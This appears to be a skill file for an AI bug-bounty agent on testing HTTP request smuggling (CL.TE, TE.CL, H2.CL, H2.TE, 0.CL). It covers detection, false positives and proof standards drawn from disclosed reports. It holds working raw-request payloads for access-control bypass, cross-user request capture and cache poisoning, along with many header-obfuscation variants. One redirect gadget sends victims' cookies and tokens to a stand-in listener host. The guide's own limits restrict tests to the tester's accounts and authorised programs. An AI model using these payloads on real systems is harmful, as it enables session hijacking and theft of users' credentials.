---
name: http-request-smuggling
description: HTTP request smuggling testing covering CL.TE, TE.CL, H2.CL, H2.TE, and HTTP/2 desync techniques with practical detection and exploitation methodology
---

# HTTP Request Smuggling

HTTP request smuggling (HRS) exploits disagreements between a front-end proxy and a back-end server about where one HTTP request ends and the next begins. When the two systems parse `Content-Length` and `Transfer-Encoding` headers differently, an attacker can prefix a hidden request to the back-end's socket, which is then prepended to the next legitimate user's request. The impact ranges from bypassing front-end security controls to full cross-user session hijacking.

## Attack Surface

**Infrastructure Topologies**
- CDN or load balancer in front of origin server (Cloudflare, Nginx, HAProxy, AWS ALB)
- Reverse proxy chains (Nginx → Gunicorn, HAProxy → Node.js, Varnish → Apache)
- API gateways forwarding to microservices
- HTTP/2 front-end to HTTP/1.1 back-end translation (H2.CL / H2.TE)
- Tunneling servers or WAFs that terminate and re-forward requests

**HTTP Versions in Play**
- HTTP/1.1: CL.TE and TE.CL classic smuggling
- HTTP/2: H2.CL (downgrade injects Content-Length) and H2.TE (injects Transfer-Encoding)
- HTTP/3: emerging QUIC-based desync (less common, research-stage)

**Parser Differentials**
- Treatment of duplicate `Content-Length` headers
- Handling of `Transfer-Encoding: chunked` when `Content-Length` is also present
- Chunk size obfuscation via whitespace, tab, case, or invalid extensions

## High-Value Targets

- Front-end security controls (authentication bypass via desync)
- Endpoints shared by many users (high-traffic APIs, chat, feeds)
- Request capture endpoints (search, logging, analytics)
- Session-sensitive endpoints (auth callbacks, account settings)
- Internal admin interfaces proxied through the same connection pool

## Core Concepts

### CL.TE — Front-end uses Content-Length, Back-end uses Transfer-Encoding

Front-end reads `Content-Length: X` bytes and forwards. Back-end reads until the `0\r\n\r\n` chunk terminator. Attacker appends a hidden request after the `0` terminator that the front-end considers part of the same body but the back-end treats as a new request.

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

G
```
The `G` is left in the back-end's socket buffer and prepended to the next request.

### TE.CL — Front-end uses Transfer-Encoding, Back-end uses Content-Length

Front-end reads chunked body to completion. Back-end reads only `Content-Length` bytes, leaving the remainder on the socket.

```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


```

### H2.CL — HTTP/2 Front-end Downgrades to HTTP/1.1, Injects Content-Length

HTTP/2 has no `Content-Length` vs `TE` ambiguity in its own framing. But when the front-end downgrades to HTTP/1.1 for the back-end, an attacker can inject a `content-length` header in the HTTP/2 request that conflicts with the actual body length. Note: `content-length` is a regular HTTP/2 header — pseudo-headers are exclusively `:method`, `:path`, `:authority`, and `:scheme`:
```
:method POST
:path /
:authority target.com
content-type application/x-www-form-urlencoded
content-length: 0

SMUGGLED_PREFIX
```

### H2.TE — HTTP/2 Injects Transfer-Encoding Header

Inject `transfer-encoding: chunked` in HTTP/2 headers (which the HTTP/2 spec forbids, but some front-ends pass through). Back-end receives both headers, may prefer TE over CL.

```
:method POST
:path /
transfer-encoding: chunked

0

SMUGGLED
```

### CL.0, 0.CL, and Double Desync

In CL.0, the front end honors `Content-Length` while the back end ignores the body; in 0.CL the front end ignores it while the back end expects it. The latter commonly deadlocks until an early-response gadget responds without consuming the body and keeps the connection open. Test redirects and early errors for that specific connection behavior. A subsequent controlled request can expose the boundary shift; two successive desyncs can convert 0.CL into CL.0. A lone timeout or 400 does not establish that chain.

Include `Expect: 100-continue` handling and interim/final response sequencing in differential tests. Calculate offsets from what the back end receives, including proxy-added headers. Use controlled follow-up requests to establish which bytes are consumed and which response belongs to each request ([HTTP/1.1 must die](https://portswigger.net/research/http1-must-die), [0.CL walkthrough](https://portswigger.net/blog/http-1-1-must-die-conquering-the-0-cl-challenge)).

## Key Vulnerabilities

### Front-End Security Control Bypass

A front-end proxy enforces authentication or IP restriction by checking request headers and blocking or allowing based on rules. If a smuggled prefix bypasses the front-end (because it's buried in a prior request's body from the front-end's view), the back-end processes it without the security check.

**PoC structure (CL.TE):**
```http
POST /not-restricted HTTP/1.1
Host: target.com
Content-Length: 100
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
X-Forwarded-Host: target.com
Content-Length: 10

x=1
```
The `GET /admin` is seen by the back-end as a new, legitimate request originating from the trusted proxy IP.

### Cross-User Request Capture

Poison the back-end socket with a partial request prefix that captures the next victim user's request (including their cookies, tokens, request body) into the response of a controlled endpoint (search, comment submission).

**PoC structure (CL.TE capture):**
```http
POST /search HTTP/1.1
Host: target.com
Content-Length: 120
Transfer-Encoding: chunked

0

POST /search HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

q=
```
`Content-Length: 100` in the smuggled prefix is longer than the actual smuggled body, so the back-end waits for 100 bytes — which it sources from the *next* user's request. The `/search` endpoint reflects the query, capturing headers and body of the subsequent request.

### Response Queue Poisoning

On pipelined connections, cause a misaligned response to be delivered to the wrong user (HTTP/1.1 response queue poisoning). Used to deliver attacker-controlled content or steal another user's response.

### Request Reflection / Cache Poisoning Chain

Smuggle a prefix that hits a cacheable endpoint with an injected `Host` header. If the cache stores the response keyed only on URL, the poisoned response is served to all users requesting that URL.

### WebSocket Handshake Hijacking

If the proxy performs WebSocket upgrade, a smuggled `Upgrade` request can hijack an existing WebSocket connection from a subsequent user.

## Detection Techniques

### Timing-Based Detection

**CL.TE:** Send a request where `Content-Length` is complete but `Transfer-Encoding` body is missing the `0\r\n\r\n` terminator. A CL.TE-vulnerable back-end waits for the terminator, causing a timeout.

```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

3
abc
X
```
If response is delayed 10–30 seconds, CL.TE desync likely.

**TE.CL:** Send a request with a complete chunked body (including the `0\r\n\r\n` terminator so the front-end is satisfied) but with `Content-Length` set to **more** bytes than the body actually provides. The back-end, using Content-Length, waits for the remaining bytes that never arrive — producing a 10–30 second timeout. Setting Content-Length *less* than the body causes socket poisoning (differential-response detection), not a timeout.

### Differential Response Detection

Send two requests in sequence. If the second request receives an unexpected response (error, redirect, wrong content), the first may have poisoned the socket. Use a unique string in the smuggled prefix to confirm.

### Content-Length + Transfer-Encoding Combination

```http
Transfer-Encoding: xchunked        # non-standard value, some FE ignore, BE accept
Transfer-Encoding: chunked         # leading space before value (0x20 byte after colon+space)
Transfer-Encoding:	chunked        # tab character before value
Transfer-Encoding: x
Transfer-Encoding: chunked         # duplicate TE headers, BE uses last
```

## Transfer-Encoding Obfuscation

To force TE disagreement:
```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked       # space before colon
X: X<CRLF>Transfer-Encoding: chunked # header injection — inject actual CRLF bytes at <CRLF>, not the literal string \r\n
Transfer-Encoding: chunked<CRLF>Transfer-Encoding: x  # TE twice — inject actual CRLF bytes at <CRLF>
```

## HTTP/2-Specific Detection

- Send HTTP/2 requests with an injected `content-length` regular header that differs from the actual body length
- Inject `transfer-encoding: chunked` in HTTP/2 headers (spec-forbidden but sometimes passed through)
- Use HTTP/2 header injection: inject newlines in header values if the front-end passes them to HTTP/1.1 back-end unescaped
- Observe whether the HTTP/2 connection ID corresponds to a persistent HTTP/1.1 connection to the back-end (connection reuse amplifies impact)

## Testing Methodology

1. **Map the proxy chain** — identify front-end (CDN, load balancer, WAF) and back-end (app server)
2. **Probe CL.TE** — send a timing probe with mismatched chunked terminator; observe delay
3. **Probe TE.CL** — send a timing probe with complete chunked body but Content-Length larger than the actual body; observe back-end timeout
4. **Obfuscate TE header** — try each obfuscation variant (tab, extra space, duplicate, non-standard value)
5. **Confirm with differential response** — send two rapid identical requests; if second gets an unexpected response, socket is poisoned
6. **Attempt bypass exploit** — craft a smuggled `GET /admin` or restricted endpoint and observe if back-end accepts it
7. **Capture (own traffic only)** — poison with a partial POST to a reflective endpoint, then immediately send your *second account's* request on the same path so it fills the buffer; never leave a capture prefix waiting for real users
8. **Test H2.CL/H2.TE** — repeat the same probes over HTTP/2 connections if the target supports HTTP/2

## False Positives

- General network latency or server-side processing delays unrelated to smuggling
- Server consistently close connection after first request (no connection reuse, no socket sharing)
- HTTP/2 with full end-to-end HTTP/2 to back-end (no HTTP/1.1 downgrade, no desync surface)
- WAF or proxy that normalizes TE/CL headers before forwarding (removes the ambiguity)

## Pro Tips

1. Use Burp Suite's HTTP Request Smuggler extension as a rapid scanner, but always confirm manually — false positives are common
2. TE obfuscation is the most reliable path; `Transfer-Encoding: xchunked` works on many Apache/IIS back-ends
3. Keep smuggled prefixes short during detection; use the minimal body to confirm desync before attempting capture attacks
4. H2.CL is the most impactful modern variant — many CDNs translate HTTP/2 to HTTP/1.1 and derive `Content-Length` from the `content-length` regular header sent in the HTTP/2 request (not a pseudo-header — inject it as a normal header field)
5. In capture attacks, set `Content-Length` in the smuggled prefix larger than your partial body by 50–100 bytes to catch a full auth header from the next user
6. Every desync probe can hit a real user's request on a shared back-end connection: keep probes few, prefixes harmless (`GET /404-baz-<token>`), and capture attempts limited to your own accounts
8. `curl`/`requests` normalise framing; send raw bytes over a TLS socket (script in `http2_desync`) and HTTP/2 frames with the `h2` library
7. If timing probes are inconsistent, pipeline two requests over the same connection and look for unexpected response swapping

## Probe → signal (quick)

Run detection with timing first; never send attack payloads that capture
others' requests until a harmless differential is confirmed.

| Probe | Vulnerable signal |
|---|---|
| CL.TE timing: `Content-Length` covers a partial chunk, `Transfer-Encoding: chunked` | ~10 s delay on the probe vs instant on control |
| TE.CL timing: chunked body with a `Content-Length` shorter than it | delay |
| `smuggler -u https://target/ -m GET,POST` (installed) | reports a likely desync type |
| Differential (your own two requests on one connection): smuggle `GET /404-marker` prefix, follow with a normal request | the follow-up gets the 404-marker response |
| TE obfuscation: `Transfer-Encoding : chunked`, `Transfer-Encoding: xchunked`, tab, duplicate TE headers, `\n` vs `\r\n` | one hop honours, the other ignores |
| HTTP/2 downgrade: `content-length` in H2, CRLF in H2 header values, `transfer-encoding` in H2 | H2.CL / H2.TE desync (`http2_desync`) |
| Client-side desync / pause-based (Apache, older Node) | browser-powered desync (Kettle's research) |

## Real-world patterns

`search_disclosed_reports(query="request smuggling", vuln_class="request_smuggling")`:

- Slack #737140 — mass account takeover by stealing session cookies through smuggling.
- Zomato #771666 — bulk theft of `X-Access-Token` via smuggling.
- data.gov #726773 — request smuggling on labs.data.gov.
- Node.js #922597, #735748 — parser-level smuggling bugs; Apache #1667974 — pause-based desync.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Trailer sections.** Chunked trailers without a colon or over a size limit desynchronise some servers (Tomcat CVEs).
- **Client-side desync.** Servers that ignore `Content-Length` on certain POST endpoints let a browser poison its own connection — exploitable from a web page, no proxy needed.
- **Duplicate `Transfer-Encoding`.** TE.TE with one obfuscated header.
- Detect with timing (a request that hangs until the back end times out) before any poisoning, and keep probes on your own connection.

## Proof standard (Baz)

- Timing table (control vs probe, 3 runs) and a **self-contained** differential: both requests yours, the second response showing the smuggled prefix's effect.
- Impact demo only against your own second session (e.g. capture your own victim request into a stored field) and only with program permission.
- The exact raw bytes sent, a unique marker in the smuggled prefix, and for an ACL bypass the direct 403 next to the smuggled 200.

## Triage reality

- Rejected: scanner output without a differential, timing-only results on noisy endpoints.
- Critical: capturing other users' requests/cookies, cache poisoning via desync, bypassing front-end access controls.

## Tells from disclosed reports
- **Mass session theft at API edges:** Slack `slackb.com` and Zomato `api.zomato.com` desyncs captured other users' cookies and tokens. New Relic login password theft ($3k).
- **H2 downgrade smuggling** (Basecamp $7.5k), CDN rule engines (Cloudflare transform rules with hex escapes, `host_header` newlines).
- **Stored XSS bypass via smuggling plus cache** (PayPal $20k).
- Run a smuggling scanner against each distinct front end, then prove it with a harmless request captured from your own second session.
- **Header obfuscations that split parsers** (from Squid, webrick, llhttp and Tomcat CVEs). Send each as the TE header and see whether front and back end disagree:
  - whitespace before the colon: `Transfer-Encoding : chunked`, `Transfer-Encoding\t: chunked`, `Transfer-Encoding\f: chunked`, or a leading space on the line;
  - a value matched by substring: `Transfer-Encoding: AAAchunkedBBB` (webrick's `/chunked/i`), `chunked, identity`, `xchunked`;
  - a bare CR as the header delimiter (`Foo: x\rTransfer-Encoding: chunked`), and `\r\n\rX` ending the header block (Node llhttp);
  - `Connection: close\t` or other tab-suffixed hop-by-hop values;
  - trailer tricks after the `0` chunk: a trailer line with no colon (Tomcat skipped to the next valid line, CVE-2023-45648) or an oversized trailer that throws and leaves the rest on the socket.
- **Response-side desync.** Bare CR in a status line, or a client that stops reading after `Content-Length` when decoding is off (curl 8.1+), lets one response poison the next on a reused connection. Matters when the target sits behind a proxy that pools connections.
- **Client-side desync** (Tomcat CVE-2024-21733): an endpoint that ignores `Content-Length` on POST lets a browser `fetch()` desync its own connection, with no proxy needed. Look for endpoints that answer before reading the body (static files, redirects, 404s on POST).
- **CRLF that reaches a header** (`redirect_uri=%0d%0aX-Injected:1` on Bugzilla OAuth, `file_name` on Pangle) is response splitting: set a cookie, or inject `Content-Type: text/html` and a body for XSS.
- **Absolute-URI redirect gadget for victim-side proof** (Slack #737140, Zomato #771666, DoD #1120982). Smuggle `GET https://collab.example/ HTTP/1.1\r\nX: X` with no trailing CRLF, so the next victim's request line is absorbed into the `X` header. The backend answers the absolute URI with a 301/302 to your host, the victim's client follows, and cookies or `X-Access-Token` land in your listener (mobile API clients re-send the token on redirect). Run it against your own second session, not a real user.
- **TE obfuscations that paid on live targets** (all CL.TE or TE.CL against a CDN or LB): `Transfer-Encoding : chunked` (Slack, Stripo, labs.data.gov), `Transfer-Encoding:\tchunked` (Zomato), `Transfer-Encoding\t:\tchunked` (Acronis), leading-space ` Transfer-Encoding: chunked` (Magic, error response leaked the next request's headers), duplicate `chunked` + `identity` / `foo` TE headers (Basecamp, launchpad). Try every variant on every distinct front end; only one of them usually splits it.
- **Last-chunk and header-end variants.** `00` as the last chunk plus a smuggled GET (Helium and Brave, #867952, #866382); bare LF inside an injected header (`Fooz: bar\nTransfer-Encoding: chunked`, DoD #526880); `X-Abc:\rxTransfer-Encoding: chunked` (Node, $1800); `Content[CR]Length` turned into a hyphen. When one variant fails, change the delimiter byte (CR, LF, FF, VT, TAB) before giving up.
- **Cheap success signal: an endpoint whose status flips.** Send the attack then a normal request to a login or authenticated path; seeing 200 instead of the usual 401 (Brave #867952) or a 404 on a path that exists proves the desync without capturing anything. With Turbo Intruder, 1 attack to roughly 14 normal requests on a single connection (labs.data.gov #726773) raises the hit rate when you share the backend pool with noise.
- **Pin the IP when DNS fans out.** DoD #526880: only some A records sat behind the vulnerable proxy, so results flip between runs. Resolve each IP and test them one by one with the right `Host` before declaring a target clean or flaky.
- **Rewrite the victim's request into your own write endpoint for proof.** Twitter/Periscope ($560, #713285, #715996): the smuggled prefix is a POST to "edit profile description" or "tweet" with a large `Content-Length`, so the next request's headers become the body stored in your own account. This shows capture end to end with only your own two sessions.
- **Smuggled host headers poison redirects and caches.** Basecamp #919175 smuggled `GET /x` with `X-Forwarded-Host: requestbin` and `X-Forwarded-Proto: http` and got an off-site redirect cached for the next visitor; launchpad #867577 and Acronis #1063627 used `Host: collab` on a smuggled POST to redirect users. A port-443 request over plain http that gets a host-based redirect is the gadget to look for.
- **Platform config fields that write headers are a smuggling source.** Cloudflare transform rules (`concat("-","\x0d\x0aTransfer-Encoding: chunked")`, $6000, #1478633) and Origin Rules `host_header` (CRLF, $3100, #1575912, bypassing Cloudflare Access to the internal origin) turned a config setting into a header injection or desync. Any dashboard field that becomes a request header deserves a newline test.
- **Parser-specific quirks worth a direct test.** Chunk extension containing a bare `\n` (`2 \nxx`) split Node from ATS (#1238099); duplicate TE (`chunked` + `chunked-false`) let a request skip a haproxy path-deny ACL for `/flag` (#1002188, $250); `maxHeadersCount` truncation hid `Content-Length` from a proxy that rebuilt headers (#3564941); obs-fold `Transfer-Encoding: chunked\r\n , identity` (#1501679); a `Content-Length : 5` with a space before the colon (#1238709, $250).
- **Tomcat and Apache IBB CVEs pay $2.4k-$4.7k.** Oversized trailer (IOException, the rest parsed as a new request, #2280391), trailer without a colon (#2299692), POST `Content-Length` ignored (CSD, CVE-2024-21733), pause-based desync on Apache (#1667974, $4000), `mod_proxy_ajp` smuggling into an AJP backend (CVE-2022-26377, $2400). For open-source targets, send the parser edge cases directly; no real topology is needed.
- **Not a finding without victim control.** A Cloudflare cross-tenant Host swap (#214436) was rejected because the attacker could not set the victim's headers; scanner timing hits without a differential get closed.
